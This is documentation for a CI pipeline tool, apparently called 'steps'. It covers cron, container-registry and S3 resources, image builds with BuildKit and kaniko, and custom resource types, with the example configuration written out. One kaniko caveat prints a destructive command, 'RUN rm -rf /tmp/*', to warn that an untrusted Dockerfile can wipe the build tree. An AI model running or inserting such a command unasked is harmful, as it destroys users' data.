**A first check is careful.** With nothing recorded there is no "since", so the check fires only if a slot fell in the **last hour** — a nightly pipeline set at three in the afternoon waits for two in the morning, and an every-ten-minutes one starts within its first poll. `fire_immediately: true` fires at once instead. This is a `steps web` behavior: `steps run` and `steps test` have no cursor, so every run of theirs is a first check — a get of a resource with no slot in the last hour fails as `no versions available`, which is the truth, and `fire_immediately` is how a one-shot run asks for the time regardless.

```yaml noexec=schedule
resources:
  - name: nightly
    type: cron
    source:
      expression: "0 2 * * 1-5"    # two in the morning, Monday to Friday
      location: America/New_York

jobs:
  - name: report
    plan:
      - get: nightly
        trigger: true
      - task: summarize
        inputs: [nightly]
        run: echo "report for $(cat nightly/timestamp)"
```

There is deliberately no `out:` — `put: tick` is a load error. A step that wants the current time has `date`; a version whose only meaning is "now" is not something to publish. `tags:` is refused too, as for every type that runs inside this process: there is nothing to place.

## The built-in `registry-image` type

`type: registry-image` is an image in an OCI registry: Docker Hub, ghcr.io, a cloud provider's, or one on this machine. Its check finds the digest a tag points at, its get names that digest so a later step can [run in exactly that image](infra.md#an-image-a-get-fetched), and its put pushes an image a build made. Modeled on Concourse's [registry-image resource](https://github.com/concourse/registry-image-resource), with its source and params names.

```yaml registry=private
resources:
  - name: app-image
    type: registry-image
    source:
      repository: ghcr.io/acme/app  # the image name, registry host included
      tag: latest                    # optional; latest when unset
      username: robot                # the registry login, used for check, get and put
      password_env: REGISTRY_TOKEN   # the NAME of the variable holding its password or token

jobs:
  - name: inspect
    plan:
      - get: app-image
      - task: show
        inputs: [app-image]
        run: cat app-image/tag && grep -c '^sha256:' app-image/digest
        assert:
          stdout: "latest1"
    assert:
      execution: [app-image, show]
      outcome: succeeded
```

| `source:` field | required | meaning |
|---|---|---|
| `repository` | yes | the image name without a tag or digest, as a pull would name it: `ghcr.io/acme/app`, `alpine` for Docker Hub's, `localhost:5050/tools` |
| `tag` | no | the one tag the check follows; `latest` when unset |
| `username` | with `password_env` | the login's user name. A registry that takes a token alone (ghcr.io) still wants one: any name will do |
| `password_env` | with `username` | the **name** of the variable holding the password or token, read from the resource's [`secrets:`](secrets.md) first and the daemon's environment otherwise, as a GitHub type's `token_env` is |
| `ca_certs` | no | PEM certificates trusted beside the system's, for a registry signed by a private CA |
| `insecure` | no | `true` skips TLS verification and allows plain http, login included |

**The login is the resource's and nothing else's.** It goes with the check, the get, the put, and the docker daemon's pull of a step whose `image:` names this get. steps never reads docker's `config.json`, a credential helper or a keychain, so what a pipeline can reach is what its `source:` says, on any machine. With no `username` and `password_env`, every request is anonymous: a private image needs them, and pushing almost always does. A login is never sent over plain http except to a registry on this machine (`localhost`, `127.0.0.1`, `::1`), which is also the only place a registry without TLS is reached.

**A registry with its own CA, or none.** `ca_certs:` adds certificates to the system's for this resource's requests; `insecure: true` verifies nothing and allows plain http, and is the only way a login is sent over http to a registry that is not on this machine. Both are Concourse's names. Both cover steps' own requests (check, get, put) and not the docker daemon's pull of a step's `image:`, which trusts what the daemon is configured to: its `insecure-registries`, or a certificate in its `certs.d`.

```yaml noexec=network
resources:
  - name: app-image
    type: registry-image
    source:
      repository: registry.internal.example:5000/team/app
      username: robot
      password_env: REGISTRY_TOKEN
      ca_certs:
        - |
          -----BEGIN CERTIFICATE-----
          MIIBfDCCASKgAwIBAgIULT9Pz2NfEOZsWe+onzuqU9g82A8wCgYIKoZIzj0EAwIw
          JDEiMCAGA1UEAwwZcmVnaXN0cnkuaW50ZXJuYWwuZXhhbXBsZTAeFw0yNjExMTcx
          NDI1NDdaFw0zNjExMTQxNDI1NDdaMCQxIjAgBgNVBAMMGXJlZ2lzdHJ5LmludGVy
          bmFsLmV4YW1wbGUwWTATBgcqhkjOPQIBBggqhkjOPQMBBwNCAATqBGwE3UEOpvv7
          pzqZZp2rNoDidtGcwIV5wQSxue/7RWOC2Olkx1HHir/coPFKZJ7WHyowg5IOG6GH
          DMqDEHBQozIwMDAdBgNVHQ4EFgQUV3ljUSR109o8iwtb4tqHdU04M+IwDwYDVR0T
          AQH/BAUwAwEB/zAKBggqhkjOPQQDAgNIADBFAiEA+aWh/SabRB8U+tqhZCCaQHZ0
          dQOOQrj+RRAjf7kat7UCIGa/qVYKEMv7n6jzk38S5QiC7ncvc/2x9mYl8Iu+r+uS
          -----END CERTIFICATE-----

  - name: scratch-image
    type: registry-image
    source:
      repository: 10.0.0.5:5000/scratch # a lab registry on plain http
      insecure: true

jobs:
  - name: show
    plan:
      - get: app-image
      - get: scratch-image
```

**The version is `{digest}`**, the content the tag pointed at when the check ran. A new push to the tag is a new version; a push of the same content is not. A tag the registry does not have fails the check, naming it, rather than reading as "no versions yet", so a misspelled tag cannot hold a pipeline back in silence. A multi-platform image is one version: the digest of its index, which each machine's docker resolves to its own platform.

**A get fetches no layers unless asked.** It asks the registry that the digest is still there, then writes three files, because the image is pulled by whatever runs it, by digest:

| file | what it holds |
|---|---|
| `repository` | `source.repository` as written |
| `tag` | the tag the check followed |
| `digest` | the version's digest, `sha256:…` |
| `oci/` | only with `format: oci-layout`: the whole image as an [OCI layout](https://github.com/opencontainers/image-spec/blob/main/image-layout.md), every platform of a multi-platform one, its one entry the version's digest |

| `params:` field | required | meaning |
|---|---|---|
| `format` | no | `oci-layout` downloads the image into `oci/`, for a [build to start from](#building-on-a-tracked-base-image). Unset, nothing is downloaded |

Concourse's get downloads the image as a root filesystem by default; here the step that runs it does that, so `rootfs` (and `oci`, its single-platform tarball) are refused. `oci-layout` is Concourse's name and layout: a put of `oci/` to another repository pushes the same digest, which is how an image is mirrored.

### Pushing: `put`

A put pushes an image a build left in the put's inputs, to `source.tag` and any additional tags, and records the pushed digest as the resource's version: the same shape the check finds, so the next build that gets this resource sees what was pushed.

**Building is a task, not a resource**, as in Concourse (its oci-build-task, then a registry-image put). steps ships two such tasks. Each runs its builder in a container of its own, so it needs no docker CLI on this machine and no daemon login, and writes `image/image.tar`, which the put pushes from steps itself. Both take `CONTEXT`, `DOCKERFILE` and `TARGET`, so switching builders is one line:

| built-in | builder | `privileged:` | platforms | use it |
|---|---|---|---|---|
| `@builtin/oci-build` | BuildKit | yes | any, `IMAGE_PLATFORM` | where the daemon's [fence](web.md#fencing-commands-fence) is `warn` or `off` |
| [`@builtin/kaniko-build`](#building-without-privilege-builtinkaniko-build) | kaniko | no | this machine's only | under `fence: enforce`, which refuses the other |

`@builtin/oci-build` writes an OCI tarball:

```yaml registry=publish
resources:
  - name: app-image
    type: registry-image
    source:
      repository: ghcr.io/acme/app
      username: robot
      password_env: REGISTRY_TOKEN

jobs:
  - name: publish
    plan:
      - task: source                   # stands in for a get of the repository holding the Dockerfile
        outputs: [src]
        run: |
          mkdir src/app
          printf 'FROM scratch\nCOPY hello /hello\n' > src/app/Dockerfile
          echo hello > src/app/hello
          echo v1 > src/tags
      - task: "@builtin/oci-build"     # quotes required -- YAML reserves a leading @
        inputs: [src]
        params:
          CONTEXT: src/app             # the build context, and where its Dockerfile is
      - put: app-image
        inputs: [image, src]
        params:
          image: image/image.tar       # what to push
          additional_tags: src/tags    # optional; a file of whitespace-separated tags it also gets
    assert:
      execution: [source, "@builtin/oci-build", app-image]
      outcome: succeeded
```

| `@builtin/oci-build` param | default | meaning |
|---|---|---|
| `CONTEXT` | required | the build context, a path from the step's root (an input's name, and below it) |
| `DOCKERFILE` | `$CONTEXT/Dockerfile` | the Dockerfile, when it is not the context's own; a path from the step's root, so a leading `/` still starts there |
| `IMAGE_PLATFORM` | this machine's | platforms to build, comma-separated (`linux/arm64,linux/amd64`); more than one makes one multi-platform index |
| `TARGET` | the last stage | the Dockerfile stage to build |

The names are oci-build-task's. A step sets them in its [`params:`](infra.md#task-parameters-params), and a name the task does not declare is a load error. The BuildKit image, `privileged: true`, the layer cache and the reproducibility settings are the task's own; a `tasks:` entry named `@builtin/oci-build` overrides any field it sets and keeps the rest, the way an [`@builtin` agent profile](agents.md#built-in-agent-profiles-builtinname) does, so repinning BuildKit is `image:` and nothing else. A build the four params cannot say, like the one below, is a task of your own.

The put's version is the pushed digest; the next build's get of `app-image` finds it, and a [get after the put](#a-get-after-a-put-fetches-what-the-put-recorded) in the same plan fetches exactly that digest.

- **`CONTEXT` is required, and cannot be the step's root.** The step's root holds the task's cache and its `image/` output, so a `COPY .` from it would build the last build's cache and tarball into the image, and every build would push a new digest. A `CONTEXT` that is the root or above it (`.`, `./`, `src/..`, `/`, `../x`), or inside `buildkit/` or `image/`, is refused at load, by name, and so is each [`across:`](control-flow.md#across--one-step-once-per-combination) cell's; point it at the source directory, an input. What the load cannot see, a `((.:var))` filled in when the step runs or a directory that is a symlink, the task's script refuses before BuildKit starts, judging the path it resolves to, and one outside the step too. A `tasks:` entry that replaces `run:` is a build of your own, and none of this applies to it.
- **The same digest, from the cache.** An unchanged Dockerfile and context reuse every cached layer and push the digest they pushed last time: no new version, nothing downstream triggers. `SOURCE_DATE_EPOCH=0` and `rewrite-timestamp=true` pin timestamps, and BuildKit's own exporter writes no provenance or SBOM attestations, but a step whose output is not deterministic (an `apt-get install`) gives a new digest when it is rebuilt cold. The cache is exported to and imported from the `caches:` directory (`type=local`); pointing BuildKit's own `--root` there keeps no layers between builds.
- **The cache expires after 30 days unused** (`ttl: 720h`, see [task caches](workspace.md#task-caches-caches)): every Dockerfile edit and base digest adds layers that nothing else removes, and a build that runs weekly or daily never reaches it. A `tasks:` entry named `@builtin/oci-build` (or `@builtin/kaniko-build`) with its own `caches: [{path: buildkit, ttl: 168h}]` changes it, and `caches: [{path: buildkit}]` turns it off; a step's `caches:` does the same for that step.
- **Multi-platform** is `IMAGE_PLATFORM: linux/amd64,linux/arm64` (`--opt platform=...` on a build of your own); the tarball then holds one index, pushed whole, and its digest is the version. A platform other than this machine's runs under emulation, slowly.
- **`privileged: true` is the price.** BuildKit mounts and unshares, which an unprivileged container may not; a worker that cannot give that (an `ssh://` one, which runs no containers) cannot run this task. A daemon under [`fence: enforce`](web.md#fencing-commands-fence) refuses it, with [no exception](web.md#no-exceptions): build there with `@builtin/kaniko-build`, or where the fence is `warn` or `off`.

| `params:` field | required | meaning |
|---|---|---|
| `image` | yes | the image to push, as a path inside the put's inputs: an OCI layout directory, a tarball of one (BuildKit's `type=oci` output), or a `docker save` tarball. A layout must hold one image or one multi-platform index |
| `additional_tags` | no | a file of whitespace-separated tags the image also gets, beside `source.tag` |

Both paths are refused at load when they name an artifact the put does not list in its `inputs:`, and at run when one leads out of the build's tree.

### Building without privilege: `@builtin/kaniko-build`

`@builtin/kaniko-build` builds with [kaniko](https://github.com/chainguard-forks/kaniko), which runs each `RUN` in its own container rather than in a sandbox it would need privileges to make. Nothing it does needs `privileged:`, so a daemon under `fence: enforce` runs it. The step is the one above with its task's name changed:

```yaml registry=publish
resources:
  - name: app-image
    type: registry-image
    source:
      repository: ghcr.io/acme/app
      username: robot
      password_env: REGISTRY_TOKEN

jobs:
  - name: publish
    plan:
      - task: source
        outputs: [src]
        run: |
          mkdir src/app
          printf 'FROM scratch\nCOPY hello /hello\n' > src/app/Dockerfile
          echo hello > src/app/hello
          echo v1 > src/tags
      - task: "@builtin/kaniko-build"  # the one line that differs
        inputs: [src]
        params:
          CONTEXT: src/app
      - put: app-image
        inputs: [image, src]
        params:
          image: image/image.tar       # an OCI tarball, as oci-build writes
          additional_tags: src/tags
    assert:
      execution: [source, "@builtin/kaniko-build", app-image]
      outcome: succeeded
```

It takes `CONTEXT`, `DOCKERFILE` and `TARGET` as in the table above. What differs from `@builtin/oci-build`:

- **This machine's platform only.** Kaniko builds for the platform it runs on, so `IMAGE_PLATFORM` is refused at load, by name. It sets `TARGETOS`, `TARGETARCH` and `TARGETPLATFORM`, and `BUILDOS`, `BUILDARCH` and `BUILDPLATFORM` to the same platform, from the machine, which kaniko itself does not, so a Dockerfile that branches on `ARG TARGETARCH` builds as it does under BuildKit. A machine whose architecture has no such name here (anything but amd64, arm64, ppc64le and s390x) fails the build, naming it.
- **Its cache is `kaniko/`**, expiring after 720h unused as `buildkit/` does. The same `CONTEXT` rule as `@builtin/oci-build`'s holds, with `kaniko/` in place of `buildkit/`.
- **The same digest, from the cache.** `--reproducible` strips timestamps and `SOURCE_DATE_EPOCH=0` is a build arg, so the same Dockerfile and context build the same digest wherever every `RUN` is deterministic, from a warm cache or a cold one. Two caches live in the task's `caches:` path, neither needing a registry login: base images, which kaniko's warmer fetches into `--cache-dir` before the build, and every `RUN` layer, in an OCI layout kaniko reads back by `--cache-repo oci:`. As with BuildKit, a step whose output is not deterministic gives a new digest when it is rebuilt cold.
- **`RUN` runs in the step's container.** Kaniko unpacks each stage's base over the root of its own container and runs the stage there, so a `RUN` sees the step's limits ([`container_limits:`](infra.md#container-privileges-and-limits-privileged-container_limits)) and could touch the step's tree, which is mounted under `/tmp/build`: a `RUN rm -rf /tmp/*` empties it. Kaniko keeps what is mounted out of the image.
- **A Dockerfile is trusted with the step.** A `RUN` can read the step's environment and write its tree and its cache, which later builds of the same step read back, so `env:` and `secrets:` are refused at load, by name; `params:` are only the three above. A build arg that needs a credential needs `@builtin/oci-build`, whose `RUN` runs in a sandbox. Never build an untrusted Dockerfile (a pull request's branch) in a step whose later builds you trust: give it its own job or step name, since the cache is keyed by pipeline, job and step.
- **Memory scales with the image.** Kaniko holds what it builds in memory, where BuildKit streams it: an image of about 1 GB compressed (Ruby, Postgres, Chromium and a scanner's template corpus) took the executor past 7.3 GB and was killed on an 8 GB VM that built it under `@builtin/oci-build`. Give a large build's machine more memory than that.
- **No init.** Every other container steps starts has an init as PID 1, which docker mounts at `/sbin/docker-init`; kaniko could not lay a base whose `/sbin` is a symlink (any current Debian) over it. The task's shell is PID 1 in its place, and forwards a cancel or a `timeout:`'s TERM to the build rather than ignoring it as PID 1 does by default, so the step stops at once instead of when the grace ends and the container is killed; when the shell exits, the kernel ends whatever the build left running. A `tasks:` entry repinning the image keeps this; a task of your own running kaniko's image does not get it.
- **`RUN --mount` is BuildKit's.** Kaniko accepts the flag, but a `type=secret` mount is never there. A heredoc (`RUN <<EOF`) is worse: its body is dropped and the `RUN` succeeds having run nothing.

### Building on a tracked base image

When the base image is a resource too, a new push of it is a new version: `trigger: true` on its get starts the build, and the build takes its `FROM` from the exact image that get downloaded, not from whatever the tag points at by the time BuildKit asks. The base's login is the resource's, so a private base needs nothing inside the build.

```yaml registry=rebuild
tasks:
  - name: oci-build
    image: moby/buildkit:v0.17.3
    privileged: true
    caches:
      - path: buildkit
    run: |
      buildctl-daemonless.sh build \
        --frontend dockerfile.v0 --local context=src --local dockerfile=src \
        --oci-layout base=base-image/oci \
        --opt "context:ghcr.io/acme/base=oci-layout://base@$(cat base-image/digest)" \
        --export-cache type=local,dest=buildkit,mode=max --import-cache type=local,src=buildkit \
        --opt build-arg:SOURCE_DATE_EPOCH=0 \
        --output type=oci,dest=image/image.tar,rewrite-timestamp=true

resources:
  - name: base-image
    type: registry-image
    source:
      repository: ghcr.io/acme/base
      username: robot
      password_env: REGISTRY_TOKEN

  - name: app-image
    type: registry-image
    source:
      repository: ghcr.io/acme/app
      username: robot
      password_env: REGISTRY_TOKEN

jobs:
  - name: publish
    plan:
      - get: base-image
        trigger: true                  # a new base starts a rebuild
        params:
          format: oci-layout           # download it, every platform, into base-image/oci
      - task: source                   # stands in for a get of the repository holding the Dockerfile
        outputs: [src]
        run: |
          printf 'FROM ghcr.io/acme/base\nCOPY hello /hello\n' > src/Dockerfile
          echo hello > src/hello
      - task: oci-build
        inputs: [src, base-image]
        outputs: [image]
      - put: app-image
        inputs: [image]
        params:
          image: image/image.tar
    assert:
      execution: [base-image, source, oci-build, app-image]
      outcome: succeeded
```

- **`--oci-layout base=…` and `context:<name>=oci-layout://base@<digest>`** are BuildKit's: the first names the downloaded layout, the second answers the Dockerfile's `FROM ghcr.io/acme/base` from it, so the Dockerfile stays one a plain `docker build` also builds. Concourse's oci-build-task does the same through `IMAGE_ARG_*`, which asks the Dockerfile for an `ARG`.
- **A multi-platform base** is one layout holding every platform; a build with `--opt platform=linux/amd64,linux/arm64` takes each platform's base from it.
- **The digest file pins it.** A get's `params:` are part of its cache key, and its version is the digest, so an unchanged base is the same get, and the build that follows reuses its cache.

`tags:` is refused, as for every type that runs inside this process: check, get and put are steps' own requests, made from this machine.

## The built-in `s3` type

`type: s3` is objects in an S3 bucket, on AWS or anything else that speaks S3 (MinIO, Cloudflare R2, Google Cloud Storage's S3 endpoint). Its check finds versions, its get downloads one object, its put uploads one. Modeled on Concourse's [s3 resource](https://github.com/concourse/s3-resource), with its source and params names, plus one mode Concourse's does not have: [publishing a whole folder](#publishing-a-folder-sourceprefix).

```yaml noexec=network
resources:
  - name: release
    type: s3
    source:
      bucket: acme-releases
      regexp: builds/app-(.*).tgz        # the capture group is the version
      region_name: us-west-2              # optional; us-east-1 when unset
      access_key_id_env: AWS_ACCESS_KEY_ID          # the NAMES of the variables holding the credential
      secret_access_key_env: AWS_SECRET_ACCESS_KEY
    secrets:
      AWS_ACCESS_KEY_ID: ((ci:aws_key_id))
      AWS_SECRET_ACCESS_KEY: ((ci:aws_secret))

jobs:
  - name: publish
    plan:
      - task: build
        outputs: [out]
        run: tar -czf out/app-1.4.0.tgz -T /dev/null
      - put: release
        inputs: [out]
        params:
          file: out/app-*.tgz             # a glob that must match exactly one file
          content_type: application/gzip  # optional

  - name: deploy
    plan:
      - get: release
        trigger: true
        params: {unpack: true}            # extract the .tgz in place
      - task: inspect
        inputs: [release]
        run: ls -R release && cat release/version
```

| `source:` field | required | meaning |
|---|---|---|
| `bucket` | yes | the bucket's name |
| `regexp` | one of the three | a `/`-separated pattern matched against whole keys, as if anchored at both ends. Its capture group (the one named `version`, else the first) is the version |
| `versioned_file` | one of the three | one key in a bucket with [versioning](https://docs.aws.amazon.com/AmazonS3/latest/userguide/Versioning.html) on; each upload of it is a version |
| `prefix` | one of the three | a folder to [publish into](#publishing-a-folder-sourceprefix), ending in `/`; put only |
| `region_name` | no | the bucket's region; `us-east-1` when unset |
| `endpoint` | no | a server that is not AWS, as a scheme and a host only (no path): `https://minio.internal:9000` |
| `use_path_style` | no | address the bucket in the path (`endpoint/bucket/key`) rather than as a host name; most servers that are not AWS need it. A bucket with a dot in its name is always addressed this way over `https`, as its name cannot be a host under S3's certificate |
| `skip_download` | no | a get writes the files that name the object and downloads nothing |
| `private` | no | the `url` file a get writes is a link [presigned](https://docs.aws.amazon.com/AmazonS3/latest/userguide/ShareObjectPreSignedURL.html) for 24 hours, and no `url` is shown beside a version |
| `access_key_id_env`, `secret_access_key_env` | together | the **names** of the variables holding the credential, read from the resource's [`secrets:`](secrets.md) first and the daemon's environment otherwise |
| `session_token_env` | no | the name of the variable holding a temporary credential's session token |
| `enable_aws_creds_provider` | no | with no credential named, sign with the one [this machine's own AWS setup](#machine-credentials-enable_aws_creds_provider) holds instead of going anonymous |

**With no credential, requests are anonymous**, as Concourse's are: a public bucket needs none, and this machine's own AWS configuration (`~/.aws`, an instance profile) is never read unless the source asks for it, so what a pipeline can reach is what its `source:` says.

**A version under `regexp` is `{path}`**, the object's key. Versions are ordered by the number the capture group holds, not by upload time or by name, so `app-1.10.0.tgz` is newer than `app-1.9.0.tgz`. A file the pattern matches whose capture is not a version (numbers and words separated by dots, with an optional `-pre` and `+post` part) fails the check, naming the file. Each `/`-separated piece of the pattern matches one piece of the key, so `builds/app-(.*).tgz` never matches `builds/app-1/x.tgz`.

**A version under `versioned_file` is `{version_id}`**, the id the bucket gave that upload. A bucket without versioning fails the check and the put, saying so.

```yaml noexec=network
resources:
  - name: config
    type: s3
    source:
      bucket: acme-config
      versioned_file: prod/settings.json
      endpoint: https://minio.internal:9000
      use_path_style: true
      skip_download: true
      private: true                 # the url file is a link good for 24 hours
      access_key_id_env: MINIO_KEY
      secret_access_key_env: MINIO_SECRET
      session_token_env: MINIO_SESSION

jobs:
  - name: apply
    plan:
      - get: config
        trigger: true
        params: {skip_download: false}   # this get does download; a get's param overrides the source's
      - task: show
        inputs: [config]
        run: cat config/settings.json
```

**A get writes Concourse's files**, under Concourse's names:

| file | what it holds |
|---|---|
| the object | under the last piece of its key (`app-1.4.0.tgz`), unless `skip_download`; with `params.unpack`, what it held instead |
| `version` | the number the capture group held, or the version id |
| `url` | the object's URL, unsigned; with `private: true`, a link anyone holding it can download the object with for 24 hours |
| `s3_uri` | `s3://bucket/key`, for a tool that takes one |

**`params: {unpack: true}` extracts what the get fetched, in place**, as Concourse's does. The kind is read from the file's first bytes, not its name:

- a tar or a zip is extracted, and the archive removed;
- a gzip or bzip2 file is decompressed, and if what it held is a tar, that is extracted and removed too, so `app.tgz` and `app.tar.bz2` leave only their contents. A lone compressed file keeps its name less `.gz` or `.bz2` (`notes.txt.gz` becomes `notes.txt`); a gzip whose name has no `.gz` or `.tgz` suffix fails the get, and a bzip2 file with no `.bz2` gains `.out`, which is how `gunzip` and `bunzip2` name them;
- anything else fails the get with `not an archive`;
- under `skip_download` there is nothing to unpack, and it is ignored.

It runs where the transfer runs, with that machine's `tar`, `unzip`, `gunzip`, `bunzip2` and `od` (in the `curlimages/curl` image on a container worker, busybox's), so those join `curl` as requirements on a machine that unpacks. The `version`, `url` and `s3_uri` files are written after extraction, so an archive holding a file by one of those names loses it, as in Concourse.

**`private: true` makes `url` a credential.** It is for a bucket that refuses anonymous reads, so a later step, or a person the link is passed to, can fetch the object without the bucket's keys. Treat the file as a password for a day: steps masks the link in the output of the build that signed it, but the artifact holds it as written, and it stops working early if it was signed with a temporary (`session_token_env`) credential that expires first. With no credential to sign with, `url` stays the plain address, as in Concourse. The `url` fact shown beside a version is left out either way, for get and put alike. A private get is never served from the [resource cache](workspace.md#cross-build-resource-cache): each build fetches again and signs its own link, rather than being handed an older one.

**A put uploads the one file `params.file` matches.** Under `regexp` it lands in the pattern's directory under its own name (`out/app-1.4.0.tgz` becomes `builds/app-1.4.0.tgz`), and the version is that key. Under `versioned_file` it becomes a new version of that key. A glob matching no file, or more than one, fails the put and lists what matched. As in Concourse, nothing checks the uploaded name against `regexp`: a file it does not match is uploaded, and no check will ever report it.

### Machine credentials: `enable_aws_creds_provider`

A daemon running on AWS usually has a credential of its own, from an instance role, and a pipeline can borrow it instead of naming keys:

```yaml noexec=network
resources:
  - name: release
    type: s3
    source:
      bucket: acme-releases
      regexp: builds/app-(.*).tgz
      enable_aws_creds_provider: true   # sign with this machine's own AWS credential

jobs:
  - name: deploy
    plan:
      - get: release
      - task: show
        inputs: [release]
        run: cat release/version
```

steps reads the credential the AWS SDK's default chain finds: the `AWS_ACCESS_KEY_ID` family of variables, `~/.aws` and `AWS_PROFILE`, then a container or instance role. A credential the source names with `access_key_id_env` still wins, as in Concourse; and a machine with none fails the step, naming the field, rather than going anonymous.

**This moves the trust boundary.** Without it, a pipeline reaches only what its own `source:` and `secrets:` give it. With it, any pipeline set on this daemon reaches whatever the daemon machine's AWS identity can, in any bucket, and a pipeline author no longer needs to hold a key to do so. Turn it on only where everyone who can set a pipeline here may use that identity, and give the machine's role no more than those pipelines need.

Two more differences from Concourse, where the credential is the *worker's*: here it is always the machine steps runs on, since signing happens there and a worker only ever receives links; and a temporary credential (an instance role's is) is read once per step, so a link signed with it stops working when that credential expires, even if the link's own hour, or a `private` url's day, has not passed.

### Publishing a folder: `source.prefix`

`regexp` and `versioned_file` are for one artifact that has versions. A job that ends by handing over a set of files (a report and its attachments, a build's logs, a rendered site) has neither one file nor a version, and under those two modes would have to tar the set first. `source.prefix` is for that: the resource names a folder in the bucket, and a put uploads every file under `params.dir` beneath it, relative paths kept.

```yaml noexec=network
resources:
  - name: reports
    type: s3
    source:
      bucket: acme-reports
      prefix: nightly/                  # the folder the files land in; ends in /
      access_key_id_env: AWS_ACCESS_KEY_ID
      secret_access_key_env: AWS_SECRET_ACCESS_KEY

jobs:
  - name: report
    plan:
      - task: write
        outputs: [deliver]
        run: |
          mkdir -p deliver/2026-11-27/charts
          echo "all green" > deliver/2026-11-27/summary.md
          echo "<svg/>" > deliver/2026-11-27/charts/latency.svg
      - put: reports
        inputs: [deliver]
        params:
          dir: deliver                  # every file under it is uploaded
```

That put leaves `nightly/2026-11-27/summary.md` and `nightly/2026-11-27/charts/latency.svg` in the bucket. The task decides the layout, so a per-run folder is a directory the task names; nothing in the resource has to be templated.

- **Publish-only.** There are no versions to find, so a `get` of such a resource is refused at load, and it is never checked. The put's recorded version is `{prefix, files}`: the folder and how many files went up.
- **It adds and overwrites; it never deletes.** A file already in the bucket under the same key is replaced, and one the folder no longer holds stays where it is. This is an upload, not a sync.
- **Regular files only.** A symlink is skipped rather than followed, and an empty directory uploads nothing; a `dir` holding no files at all fails the put, since a delivery of nothing is a mistake more often than a wish.
- **Any file name goes up as it is**, spaces, brackets and quotes included, except one with a line break in it, which fails the put before anything is sent.
- **`params.content_type` is refused here**: it describes one file. A folder's files go up with no `Content-Type`.
- **`prefix` cannot be the bucket's root.** It has to name a folder.
- **A failure partway leaves what was already uploaded.** The files go up in order, and the put stops at the first one the bucket refuses.

### Where the bytes go: `tags:` on an s3 resource

The check lists the bucket from the steps process, which is the only part that needs the credential. A get or put then signs a link to the one object, good for an hour, and hands it to `curl`, which runs wherever the step is placed:

- **With no `tags:`**, `curl` runs on this machine, which needs it installed.
- **On an `ssh://` worker**, `curl` runs on the worker, which needs it installed.
- **On a worker that runs containers** (`local:`, `docker+ssh://`, `aws://`, `gcp://`, `do://`, `fly://`), it runs in a `curlimages/curl` container there.

So a placed get or put moves the object straight between the bucket and the worker; it never passes through the machine steps runs on, and on a docker worker what a get fetched stays there for the next step placed on it, as [any placed get's tree does](infra.md#remote-workers-tags). The credential never leaves the steps process: a worker holds a link to one object that stops working after an hour.

```yaml noexec=docker
resource_types:
  - name: s3
    image: curlimages/curl:8.11.1   # optional: the image every transfer runs in, this machine's included

resources:
  - name: dataset
    type: s3
    tags: [gpu]                     # transfers run on the worker --worker gpu=... names
    source:
      bucket: acme-datasets
      regexp: corpora/corpus-(.*).tar

jobs:
  - name: train
    plan:
      - get: dataset
      - task: count
        tags: [gpu]
        image: alpine:3
        inputs: [dataset]
        run: tar -tf dataset/corpus-*.tar | wc -l
```

What this costs:

- **The endpoint has to be reachable from where the transfer runs.** A MinIO on this machine's `localhost` is not reachable from a worker.
- **A file over 5 GB goes up in parts** ([multipart](https://docs.aws.amazon.com/AmazonS3/latest/userguide/mpuoverview.html)), since S3 takes at most 5 GB in one request. steps opens the upload and signs a link for each 64 MiB part (larger for a file that would need more than 10,000); `curl` sends the parts from wherever the file is, cutting each out with `dd` into a temporary file first, so the machine needs room for one part; and steps joins them when all are in. If any part fails, steps aborts the upload so no parts are left behind, and if even that fails, the error names the upload id to abort by hand. A file of 5 GB or less is one request, as before; Concourse's resource sends anything over 5 MiB in parts, and has `disable_multipart` for a provider without multipart uploads; steps has no such switch, so a file over 5 GB to such a provider fails.
- **One connection per transfer**, where Concourse's resource downloads a large object in parallel pieces.
- **Not yet here, and refused as unknown keys**: `acl`, `download_tags`, `initial_path` and its siblings, `server_side_encryption`, `aws_role_arn`, `ca_bundle`, `skip_ssl_verification`, `disable_ssl`, `cloudfront_url`.
- **Credentials are named, not written**: Concourse's `access_key_id: AKIA…` in `source:` is `access_key_id_env:` here, because every `source:` value is stored with each version.

## Writing a resource type

A resource type is three shell commands. (For a resource that is a JSON HTTP API and nothing else, there is a second way to write them — see [expression resource types](expr.md), which trades containers and binary artifacts for concurrent HTTP and no dependency on `curl`/`jq`.) Each is a [template](templating.md) and each runs `sh -c`. This one is self-contained, so it runs anywhere:

```yaml
resource_types:
  - name: greetings
    # image: alpine:3   # optional — run these in a container instead of on the host
    config:
      check: |
        printf '[{"word": "hello"}, {"word": "hola"}]'
      in: |
        echo {{ .version.word | shellquote }} > word.txt

resources:
  - name: greeting
    type: greetings
    source: {}

jobs:
  - name: speak
    plan:
      - get: greeting
      - task: shout
        inputs: [greeting]
        run: tr a-z A-Z < greeting/word.txt
        assert:
          stdout: HOLA       # check printed oldest-first, so the LATEST is "hola"
    assert:
      execution: [greeting, shout]
      outcome: succeeded
```

**An `image:` in a private registry** takes its login in `image_login:`: `username`, and `password_env`, the **name** of a variable in the daemon's environment holding the password or token (a type has no `secrets:` of its own). steps pulls the image with that login and no other, for check, in and out alike; it reads none of docker's own. A [stock Concourse image](#running-a-stock-concourse-resource-image) says the same in its `source:`.

```yaml noexec=credentials
resource_types:
  - name: release-notes
    image: ghcr.io/acme/tools:latest
    image_login:
      username: robot               # any name, for a registry that takes a token alone (ghcr.io)
      password_env: GHCR_TOKEN      # the NAME of the variable, never the token
    config:
      check: echo '[]'
      out: publish-notes --version "$(cat build/version)"

resources:
  - name: notes
    type: release-notes
    source: {}

jobs:
  - name: publish
    plan:
      - task: build
        outputs: [build]
        run: echo 1.0.0 > build/version
      - put: notes
        inputs: [build]
```

### `check` — what versions exist?

Runs when a plan is built, and on every `steps web` poll.

- **Sees**: `{{ .source }}` and `{{ .version }}` — the last version this pipeline recorded for the resource. See [the cursor](#the-check-cursor) below.
- **Must print**: a JSON **array** of version objects to stdout, **oldest first**. A version object is a flat map of strings — `{"ref": "abc123"}`, `{"number": "87"}`. The whole object identifies the version; steps never interprets the fields.
- **Empty array** means "no versions yet". Any version mode other than `every` fails the step with `no versions available`. Under `version: every` the job exits 0 having built nothing, and says which kind of nothing it was:
  - `get: <name> cannot build; no versions exist for: <names>` — an input has never had a version at all, so no set can be assembled. The named resources are what to go look at.
  - `get: <name> has no new versions; all N already taken` — the steady state: everything this check reports has been built already. Under `--force` the line says the force did not re-open them, and the run page shows the get as skipped with the same words.
  - `get: <name> returned no versions; the N step(s) after it did not run` — the check came back empty and there is no history to fall back on, so that much plan was dropped.
